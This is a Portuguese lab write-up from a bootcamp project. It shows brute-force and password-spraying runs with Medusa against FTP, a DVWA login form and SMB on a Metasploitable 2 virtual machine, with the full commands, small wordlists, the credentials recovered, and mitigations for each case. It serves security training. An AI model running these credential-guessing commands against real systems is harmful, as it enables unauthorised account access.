
🛡️ Simulação de Ataques de Força Bruta com Medusa (FTP, Web e SMB)

Projeto prático do bootcamp da DIO demonstrando ataques de força bruta e password spraying em ambiente controlado, além das respectivas medidas de mitigação.

 🖥️ Ambiente de Testes
Atacante: Kali Linux (VirtualBox)
Alvo: Metasploitable 2 (`192.168.56.101`)
Rede: Interna (Host-Only)
Ferramentas:Medusa, Enum4linux, FTP client e Smbclient

 🚀 Execução do Ataque

Criação das wordlists:
bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

Resultado e Validação
Credencial encontrada: msfadmin / msfadmin

Validação: Acesso confirmado via terminal com ftp 192.168.56.101 (230 Login successful).

🛡️ Como Evitar (Mitigação)
Senhas fortes: Não utilizar senhas padrão ou previsíveis.

Protocolo seguro: Substituir o FTP pelo SFTP (tráfego criptografado).

Bloqueio de tentativas: Implementar ferramentas como o Fail2Ban para bloquear IPs após falhas consecutivas.

Atualizações e auditorias: Manter serviços atualizados e realizar testes periódicos.




Automação de tentativas em formulário web (DVWA) 

Resultado:
Execução
medusa -h 192.168.56.101 -u admin -P pass.txt -M web-form -m FORM:"dvwa/login.php:username=&password=&Login=Login:Login failed"

Credencial validada: admin / password

Validação: Acesso realizado com sucesso na interface web do DVWA (http://192.168.56.101/dvwa/index.php).

🛡️ Como Evitar (Mitigação Web)
Token Anti-CSRF: Implementar tokens únicos e aleatórios por requisição nos formulários de login para impedir envios automatizados em massa.

CAPTCHA e Rate Limiting: Exigir verificação humana e limitar a quantidade de tentativas por minuto/IP.

Mensagens de erro genéricas: Evitar indicar se o erro foi no usuário ou na senha e garantir redirecionamentos seguros após falhas.

 💻 Password Spraying em SMB com Enumeração de Usuários

Execução do Password Spraying (Medusa):

Enumeração de Usuários (enum4linux):
Coleta de informações via sessão nula no alvo 192.168.56.101, identificando usuários válidos do sistema (user, msfadmin, service) e compartilhamentos ativos (tmp, print$, opt, ADMIN$).

Preparação das Listas:

Bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

Execução do Password Spraying (Medusa):
Teste de poucas senhas comuns contra múltiplos usuários enumerados para evitar bloqueio de contas:

Bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
Resultado e Validação
Credencial encontrada: msfadmin / msfadmin (SUCCESS (ADMIN$ - Access Allowed))

Validação: Listagem dos compartilhamentos autenticados com smbclient -L //192.168.56.101 -U msfadmin, revelando acesso ao diretório pessoal (msfadmin).

🛡️ Como Evitar (Mitigação SMB)
Desativar Sessões Nulas (Null Sessions): Restringir o acesso anônimo ao protocolo SMB/RPC para impedir a enumeração de usuários e compartilhamentos.

Autenticação Multifator (MFA): Adicionar camadas extras de verificação para impedir acessos apenas com usuário e senha.

Senhas Fortes e Políticas de Bloqueio: Exigir complexidade de senha e bloquear IPs/contas após múltiplas tentativas falhas de login.



